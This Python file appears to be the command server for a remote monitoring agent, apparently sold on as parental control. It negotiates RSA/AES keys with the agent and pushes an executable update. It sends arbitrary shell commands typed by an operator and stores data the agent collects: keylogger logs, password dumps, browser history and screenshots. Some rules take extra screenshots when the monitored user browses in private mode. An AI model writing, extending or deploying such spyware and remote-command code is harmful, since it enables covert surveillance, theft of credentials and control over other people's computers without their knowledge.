from datetime import date, datetime
import secrets
import socket
import os
from time import sleep
from time import *          
import time
from turtle import delay
from OpenSSL import crypto
from string import ascii_letters
from string import digits
import rsa
from Crypto.PublicKey import RSA
from Crypto.Cipher import PKCS1_v1_5
from Crypto.Random import get_random_bytes
from cryptography.fernet import Fernet
from Crypto.Cipher import AES
import base64
from Crypto.Util.Padding import pad
from Crypto.Util.Padding import unpad
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
from cryptography.hazmat.primitives.padding import PKCS7
from cryptography.hazmat.backends import default_backend
from rsa import key
import sys
import Serialize_pb2
import random
import threading
import base62

def encrypt(plaintext, key):
    cipher = Cipher(algorithms.AES(key), modes.ECB(), backend=default_backend())
    encryptor = cipher.encryptor()
    padder = PKCS7(algorithms.AES.block_size).padder()
    padded_data = padder.update(plaintext) + padder.finalize()
    ciphertext = encryptor.update(padded_data) + encryptor.finalize()
    encodedciphertext = base64.b64encode(ciphertext)
    return encodedciphertext

def decrypt(ciphertext, key):
    cipher = Cipher(algorithms.AES(key), modes.ECB(), backend=default_backend())
    decryptor = cipher.decryptor()
    decodedciphertext = base64.b64decode(ciphertext)
    padded_data = decryptor.update(decodedciphertext) + decryptor.finalize()
    unpadder = PKCS7(algorithms.AES.block_size).unpadder()
    plaintext = unpadder.update(padded_data) + unpadder.finalize()
    return plaintext

client_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
client_socket.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
client_socket.bind(('localhost', 8999))
client_socket.listen(1)

def get_random_bytes(n):
    return secrets.token_bytes(n)

newestVersion = "V1.1"
fileName = 'AutoUpdate.exe'

current_dir = os.path.dirname(__file__)
newestFile = os.path.join(current_dir, "Versions", newestVersion, fileName)

def CheckIfMessageIsValid(msg):
    return msg.startswith("|Little->") and msg.endswith("<-Brother|")

def ConvertToReadableMessage(msg):
    return msg[9:len(msg)-10]

def ConvertToClientReadableMessage(msg):
    if isinstance(msg, str):
        return "|Little->" + msg + "<-Brother|"
    else:
        return b"|Little->" + msg + b"<-Brother|"

def ReceiveProtoBufMessage(conn, symmetricKey):
    data = conn.recv(512)
    output = data.decode()
    output = decrypt(ConvertToReadableMessage(str(output)).encode(), symmetricKey).decode('utf-8')
    MsgType = output.split(":")[0]
    Size = output.split(":")[1]
    if MsgType == "ProtoBuf":
        print("Size: " + Size)
        total_received = 0
        full_output = b""
        while total_received < int(Size):
            data = conn.recv(4096)
            if not data:
                break
            full_output += data
            total_received += len(data)
    return decrypt(ConvertToReadableMessage(full_output.decode()).encode(), symmetricKey)

def ReceiveCommandOutputOrProtoBufMessage(conn, symmetricKey):
    while True:
        data = conn.recv(512)
        output = data.decode()
        output = decrypt(ConvertToReadableMessage(str(output)).encode(), symmetricKey).decode('utf-8')
        print(output)
            
        MsgType = output.split(":")[0]
        size = output.split(":")[1]
        print(MsgType)
        if(int(size) != 0):
            if MsgType == "Command":
                id = output.split(":")[2]
                print("Size: " + size)
                print("ID: " + id)
                total_decrypted = 0
                decrypted_output = b""
                buffer = b""
                
                # Process chunks until we've received all the data
                while total_decrypted < int(size):
                    # Receive more data
                    data = conn.recv(4096)
                    if not data:
                        break
                    buffer += data
                    
                    # Process all complete chunks in the buffer
                    while b"<-Brother|" in buffer:
                        # Find the end of the current chunk
                        end_marker = b"<-Brother|"
                        end_pos = buffer.find(end_marker) + len(end_marker)
                        
                        # Extract one complete chunk
                        chunk = buffer[:end_pos]
                        buffer = buffer[end_pos:]  # Keep remaining data for next iteration
                        
                        # Decrypt this chunk
                        try:
                            chunk_str = chunk.decode()
                            if CheckIfMessageIsValid(chunk_str):
                                readable_chunk = ConvertToReadableMessage(chunk_str)
                                decrypted_chunk = decrypt(readable_chunk.encode(), symmetricKey)
                                decrypted_output += decrypted_chunk
                                total_decrypted += len(decrypted_chunk)
                        except Exception as e:
                            print(f"Error decrypting chunk: {e}")
                            break
                        
                        # Check if we're done
                        if total_decrypted >= int(size):
                            break
                
                output = decrypted_output.decode('utf-8')
                print(output)

                # debug
                # print("oops the size has changed...")
                # size = 0

                print(f"Total Received: {len(output)} / Size: {size}")
                if int(size) != len(output):
                    for z in range(3):
                        print("Size mismatch, requesting resend...")
                        conn.send(ConvertToClientReadableMessage(encrypt(b"INVALID<|:|>"+ f"{id}".encode(), symmetricKey)).decode().encode('utf-8'))
                        data = conn.recv(102400)
                        output = data.decode()
                        output = decrypt(ConvertToReadableMessage(str(output)).encode(), symmetricKey).decode('utf-8')
                        print(output)
                        MsgType = output.split(":")[0]
                        id = output.split(":")[1]
                        size = output.split(":")[2]
                        print(MsgType)
                        if MsgType == "Command":
                            print("Size: " + size)
                            print("ID: " + id)
                            total_decrypted = 0
                            decrypted_output = b""
                            buffer = b""
                            
                            # Process chunks until we've received all the data
                            while total_decrypted < int(size):
                                # Receive more data
                                data = conn.recv(102400)
                                if not data:
                                    break
                                buffer += data
                                
                                # Process all complete chunks in the buffer
                                while b"<-Brother|" in buffer:
                                    # Find the end of the current chunk
                                    end_marker = b"<-Brother|"
                                    end_pos = buffer.find(end_marker) + len(end_marker)
                                    
                                    # Extract one complete chunk
                                    chunk = buffer[:end_pos]
                                    buffer = buffer[end_pos:]  # Keep remaining data for next iteration
                                    
                                    # Decrypt this chunk
                                    try:
                                        chunk_str = chunk.decode()
                                        if CheckIfMessageIsValid(chunk_str):
                                            readable_chunk = ConvertToReadableMessage(chunk_str)
                                            decrypted_chunk = decrypt(readable_chunk.encode(), symmetricKey)
                                            decrypted_output += decrypted_chunk
                                            total_decrypted += len(decrypted_chunk)
                                    except Exception as e:
                                        print(f"Error decrypting chunk: {e}")
                                        break
                                    
                                    # Check if we're done
                                    if total_decrypted >= int(size):
                                        break
                            
                            output = decrypted_output
                        print(output.decode('utf-8'))
                        if(int(size) == len(output)):
                            conn.send(ConvertToClientReadableMessage(encrypt(b"VALID<|:|>" + id.encode(), symmetricKey)).decode().encode('utf-8'))
                            break
                    if int(size) != len(output):
                        print("report")
                else:
                    conn.send(ConvertToClientReadableMessage(encrypt(b"VALID<|:|>" + id.encode(), symmetricKey)).decode().encode('utf-8'))
            elif MsgType == "ProtoBuf":
                Protobuftype = output.split(":")[2]
                print("Size: " + size)
                total_decrypted = 0
                decrypted_output = b""
                buffer = b""
                
                # Process chunks until we've received all the data
                while total_decrypted < int(size):
                    # Receive more data
                    data = conn.recv(4096)
                    if not data:
                        break
                    buffer += data
                    
                    # Process all complete chunks in the buffer
                    while b"<-Brother|" in buffer:
                        # Find the end of the current chunk
                        end_marker = b"<-Brother|"
                        end_pos = buffer.find(end_marker) + len(end_marker)
                        
                        # Extract one complete chunk
                        chunk = buffer[:end_pos]
                        buffer = buffer[end_pos:]  # Keep remaining data for next iteration
                        
                        # Decrypt this chunk
                        try:
                            chunk_str = chunk.decode()
                            if CheckIfMessageIsValid(chunk_str):
                                readable_chunk = ConvertToReadableMessage(chunk_str)
                                decrypted_chunk = decrypt(readable_chunk.encode(), symmetricKey)
                                decrypted_output += decrypted_chunk
                                total_decrypted += len(decrypted_chunk)
                                print(f"Decrypted chunk: {len(decrypted_chunk)} bytes, total: {total_decrypted}/{size}")
                        except Exception as e:
                            print(f"Error decrypting chunk: {e}")
                            break
                        
                        # Check if we're done
                        if total_decrypted >= int(size):
                            break
                    
                outputb = decrypted_output
                print(f"Final decrypted size: {len(outputb)} bytes")
                
                if Protobuftype == "SimpleStringOutput":
                    outputt = Serialize_pb2.SimpleStringOutput()
                    outputt.ParseFromString(outputb)
                    print("Output: " + outputt.Output)
                    print("Condition: " + outputt.RuleIndicator.Condition)
                    print("Action: " + outputt.RuleIndicator.Action)
                
                elif Protobuftype == "HistoryDumpOutput":
                    outputt = Serialize_pb2.HistoryDumpOutput()
                    outputt.ParseFromString(outputb)
                    print("Browser Name: " + outputt.BrowserName)
                    print("User Profile: " + outputt.UserProfile)
                    if not os.path.exists(os.path.join(current_dir, outputt.BrowserName)):
                        os.mkdir(os.path.join(current_dir, outputt.BrowserName))
                    if not os.path.exists(os.path.join(current_dir, outputt.BrowserName, outputt.UserProfile)):
                        os.mkdir(os.path.join(current_dir, outputt.BrowserName, outputt.UserProfile))
                    if not os.path.exists(os.path.join(current_dir, outputt.BrowserName, outputt.UserProfile, "History Dumps")):
                        os.mkdir(os.path.join(current_dir, outputt.BrowserName, outputt.UserProfile, "History Dumps"))
                    timee = str(time.time())
                    os.mkdir(os.path.join(current_dir, outputt.BrowserName, outputt.UserProfile, "History Dumps", timee))
                    with open(os.path.join(current_dir, outputt.BrowserName, outputt.UserProfile, "History Dumps", timee, "HistoryDump.sqlite"), "wb") as history_file:
                        history_file.write(outputt.HistoryFile)
                    print("History File Size: " + str(len(outputt.HistoryFile)))
                
                elif Protobuftype == "ScreenShotOutput":
                    outputt = Serialize_pb2.ScreenShotOutput()
                    outputt.ParseFromString(outputb)
                    if not os.path.exists(os.path.join(current_dir, "Screenshots")):
                        os.mkdir(os.path.join(current_dir, "Screenshots"))
                    timee = str(time.time())
                    os.mkdir(os.path.join(current_dir, "ScreenShots", timee))
                    with open(os.path.join(current_dir, "ScreenShots", timee, "screenshot.png"), "wb") as screenshot:
                        screenshot.write(outputt.ScreenshotFile)

                elif Protobuftype == "KeyLoggerOutput":
                    outputt = Serialize_pb2.KeyLoggerOutput()
                    outputt.ParseFromString(outputb)
                    date = datetime.today().strftime('%Y-%m-%d')
                    if not os.path.exists(os.path.join(current_dir, "KeyLogs")):
                        os.mkdir(os.path.join(current_dir, "KeyLogs"))
                    if not os.path.exists(os.path.join(current_dir, "KeyLogs", date)):
                        os.mkdir(os.path.join(current_dir, "KeyLogs", date))
                    with open(os.path.join(current_dir, "KeyLogs", date, outputt.WindowTitle + ".txt"), "a") as keylog:
                        keylog.write(outputt.Log)
                
                elif Protobuftype == "PasswordDumpOutput":
                    outputt = Serialize_pb2.PasswordDumpOutput()
                    outputt.ParseFromString(outputb)
                    print(outputt.PasswordDumpString)
                    date = datetime.today().strftime('%Y-%m-%d')
                    if not os.path.exists(os.path.join(current_dir, "PasswordDumps")):
                        os.mkdir(os.path.join(current_dir, "PasswordDumps"))
                    if not os.path.exists(os.path.join(current_dir, "PasswordDumps", date)):
                        os.mkdir(os.path.join(current_dir, "PasswordDumps", date))
                    with open(os.path.join(current_dir, "PasswordDumps", date, "Dump.txt"), "w") as passwordlog:
                        passwordlog.write(outputt.PasswordDumpString)
                    
                    

def CommandTheAgent(conn, symmetricKey):
    t = threading.Thread(target = ReceiveCommandOutputOrProtoBufMessage, args = (conn, symmetricKey))
    t.start()
    for i in range(5):
        try:
            inputt = input(f"> ")
            inputType = inputt.split(":")[0]
            inputParam = inputt.split(":")[1]
            if inputType == "cmd":
                conn.send(ConvertToClientReadableMessage(encrypt(b"INTERRUPT_OBEY_TO_SERVER<|:|>" + f"{i}".encode() + b"<|:|>" + inputParam.encode(), symmetricKey)).decode().encode('utf-8'))
            elif inputType == "Power":
                conn.send(ConvertToClientReadableMessage(encrypt(b"INTERRUPT_POWER<|:|>" + inputParam.encode(), symmetricKey)).decode().encode('utf-8'))
            elif inputType == "Agent":
                if inputParam == "RESTART":
                    conn.send(ConvertToClientReadableMessage(encrypt(b"INTERRUPT_AGENT<|:|>" + inputParam.encode(), symmetricKey)).decode().encode('utf-8'))
                    main("")
            else:
                print("Invalid command format. Use <type>:<parameter>")
        except Exception:
            print("Invalid command format. Use <type>:<parameter>")

def main(oldKey):
    isFinished = False
    while not isFinished:
        conn, addr = client_socket.accept()
        print("Connection from:", addr)

        while True:
            data = conn.recv(512)
            if not data:
                break
            msg = data.decode()
            print("Received:", msg)

            if not CheckIfMessageIsValid(msg):
                print("Invalid message format.")
                conn.send(b"Invalid message format.")
                break
            if ConvertToReadableMessage(msg) == "Public:":
                data = conn.recv(2048)
                msg = data.decode()
                if not CheckIfMessageIsValid(msg):
                    print("Invalid message format.")
                    conn.send(b"Invalid message format.")
                    break
                clientPublicKey = ConvertToReadableMessage(msg)
                print("Client Public Key: ", clientPublicKey)
                k = RSA.import_key(clientPublicKey.encode('ascii'))
                Kcipher = PKCS1_v1_5.new(k)
                symmetricKey = get_random_bytes(32)
                encrypted = Kcipher.encrypt(symmetricKey)
                Test = encrypt(b"TEST MESSAGE", symmetricKey)
                print("Test Encrypted Message:", Test)
                print("Test Decrypted Message:", decrypt(Test, symmetricKey))
                print("Generated Symmetric Key:", symmetricKey)
                print("Base64 Encoded Symmetric Key:", base64.b64encode(symmetricKey))
                conn.send(ConvertToClientReadableMessage(base64.b64encode(encrypted).decode()).encode('utf-8'))
                data = conn.recv(512)
                msg = data.decode()
                if not CheckIfMessageIsValid(msg):
                    print("Invalid message format.")
                    conn.send(b"Invalid message format.")
                    break
                if decrypt(ConvertToReadableMessage(str(msg)).encode(), symmetricKey) == b'GOT_SYMMETRIC_KEY':
                    print("Got OK!")
                    conn.send(ConvertToClientReadableMessage(encrypt(b"VERIFIED_CLIENT_SERVER_SYMMETRIC_KEY", symmetricKey)).decode().encode('utf-8'))
                    data = conn.recv(512)
                    msg = data.decode()
                    if not CheckIfMessageIsValid(msg):
                        print("Invalid message format.")
                        conn.send(b"Invalid message format.")
                        break
                    msg = ConvertToReadableMessage(msg)
                    msg = decrypt(msg, symmetricKey).decode('utf-8')
                    version = msg.split("My Version is ")[1]
                    print(version)
                    if version == newestVersion:
                        conn.send(ConvertToClientReadableMessage(encrypt(b"none", symmetricKey)).decode().encode('utf-8'))
                        data = conn.recv(512)
                        msg = data.decode()
                        if not CheckIfMessageIsValid(msg):
                            print("Invalid message format.")
                            conn.send(b"Invalid message format.")
                            break
                        if decrypt(ConvertToReadableMessage(str(msg)).encode(), symmetricKey) == b'INTERRUPT_TEST':
                            conn.send(ConvertToClientReadableMessage(encrypt(b"whoami", symmetricKey)).decode().encode('utf-8'))
                            
                            data = conn.recv(512)
                            msg = data.decode()
                            msg = ConvertToReadableMessage(msg)
                            msg = decrypt(msg, symmetricKey).decode('utf-8')
                            print(msg)
                            data = conn.recv(512)
                            msg = data.decode()
                            if decrypt(ConvertToReadableMessage(str(msg)).encode(), symmetricKey) == b'INTERRUPT_TEST_FAIL':
                                print("INTERRUPT_TEST_FAIL")
                            else:
                                conn.send(ConvertToClientReadableMessage(encrypt(b"INTERRUPT_TEST_SERVER_CONFIRM", symmetricKey)).decode().encode('utf-8'))
                                data = conn.recv(512)
                                msg = data.decode()
                                msg1 = decrypt(ConvertToReadableMessage(str(msg)).encode(), symmetricKey)
                                if msg1 == b'INTERRUPT_READY_FOR_COMMAND':
                                    print("INTERRUPT_READY_FOR_COMMAND")
                                    data = conn.recv(512)
                                    msg = data.decode()
                                    msg1 = decrypt(ConvertToReadableMessage(str(msg)).encode(), symmetricKey)
                                    if msg1 == b'rules?':
                                        print("rules?") # Writing the rules
                                        conn.send(ConvertToClientReadableMessage(encrypt(b'yes', symmetricKey)).decode().encode('utf-8'))
                                        link = base62.encodebytes(b'minecraft.net')
                                        # + b'"' + link.encode('utf-8') + b'"'
                                        #conn.send(ConvertToClientReadableMessage(encrypt(b'<rule><if>[Games.PlayTime(60)]{Games.KillAll()}</if></rule>', symmetricKey)).decode().encode('utf-8'))
                                        #conn.send(ConvertToClientReadableMessage(encrypt(b'<rule><if>[Games.PlayTime(60)]{Special.SendMessage(You are OverPlaying!)}</if></rule>', symmetricKey)).decode().encode('utf-8'))
                                        conn.send(ConvertToClientReadableMessage(encrypt(b'<rule><once>Browser.HistoryDump()</once><if>[Browser.IsPrivateMode()]{<every>[5]{System.ScreenShotDesktop()}</every>}</if><if>[System.IsProcessRunning(steam)]{System.ShowMessage(No more Playing!); System.KillProcess(steam)}</if><if>[Browser.CurrentSite() == "2vpklZMd2e6dNM17XY"]{Special.SendMessage(Your son is a blocker)}</if><if>[Games.PlayTime(60)]{Games.KillAll()}</if></rule>', symmetricKey)).decode().encode('utf-8'))
                                        #conn.send(ConvertToClientReadableMessage(encrypt(b'<rule><if>[Browser.CurrentSite() == "BpvTv9A46Pl6Ent"]{System.StartKeyLog()}</if><if>[Browser.CurrentSite() != "BpvTv9A46Pl6Ent"]{System.StopKeyLog()}</if><if>[Browser.IsPrivateMode()]{System.StartKeyLog()}</if><if>[!Browser.IsPrivateMode()]{System.StopKeyLog()}</if></rule>', symmetricKey)).decode().encode('utf-8'))
                                        # conn.send(ConvertToClientReadableMessage(encrypt(b'<rule><if>[Browser.CurrentSite() == "BpvTv9A46Pl6Ent"]{System.ScreenShotDesktop()}</if><if>[Browser.IsPrivateMode()]{<every>[1]{Test.Print(The best2)}</every>}</if></rule>', symmetricKey)).decode().encode('utf-8'))
                                        #conn.send(ConvertToClientReadableMessage(encrypt(b'<rule><if>[Browser.IsPrivateMode()]{<every>[1]{Test.Print(The best2)}</every>}</if></rule>', symmetricKey)).decode().encode('utf-8'))
                                    CommandTheAgent(conn, symmetricKey)
                                elif msg1 == oldKey:
                                    print("Old key matched")
                                    conn.send(ConvertToClientReadableMessage(encrypt(b"SERVER_OLD_KEY_CONFIRM", symmetricKey)).decode().encode('utf-8'))
                                    main("")
                                else:
                                    print("Old key didnt matched")
                                    conn.send(ConvertToClientReadableMessage(encrypt(b"SERVER_OLD_KEY_DENIED", symmetricKey)).decode().encode('utf-8'))
                            
                        isFinished = True
                        break
                    else:
                        conn.send(ConvertToClientReadableMessage(encrypt(b"update", symmetricKey)).decode().encode('utf-8'))
                        conn.send(ConvertToClientReadableMessage(encrypt(bytes(f"{os.path.getsize(newestFile)}<|>{fileName}", encoding='ascii'), symmetricKey)))
                        sleep(1)

                        with open(newestFile, "rb") as f:
                            while chunk := f.read(1024):
                                encrypted = ConvertToClientReadableMessage(encrypt(chunk, symmetricKey)).decode().encode('utf-8')
                                # Send length first (4 bytes)
                                conn.send(ConvertToClientReadableMessage(encrypt(len(encrypted).to_bytes(4, "big"), symmetricKey)).decode().encode('utf-8'))
                                conn.send(encrypted)
                            conn.sendall((0).to_bytes(4, "big"))
                            print("File sent successfully.")
                            oldKey = symmetricKey
                            main(oldKey)
                            isFinished = True
                            break
                else:
                    break
                isFinished = True
                break
main("")
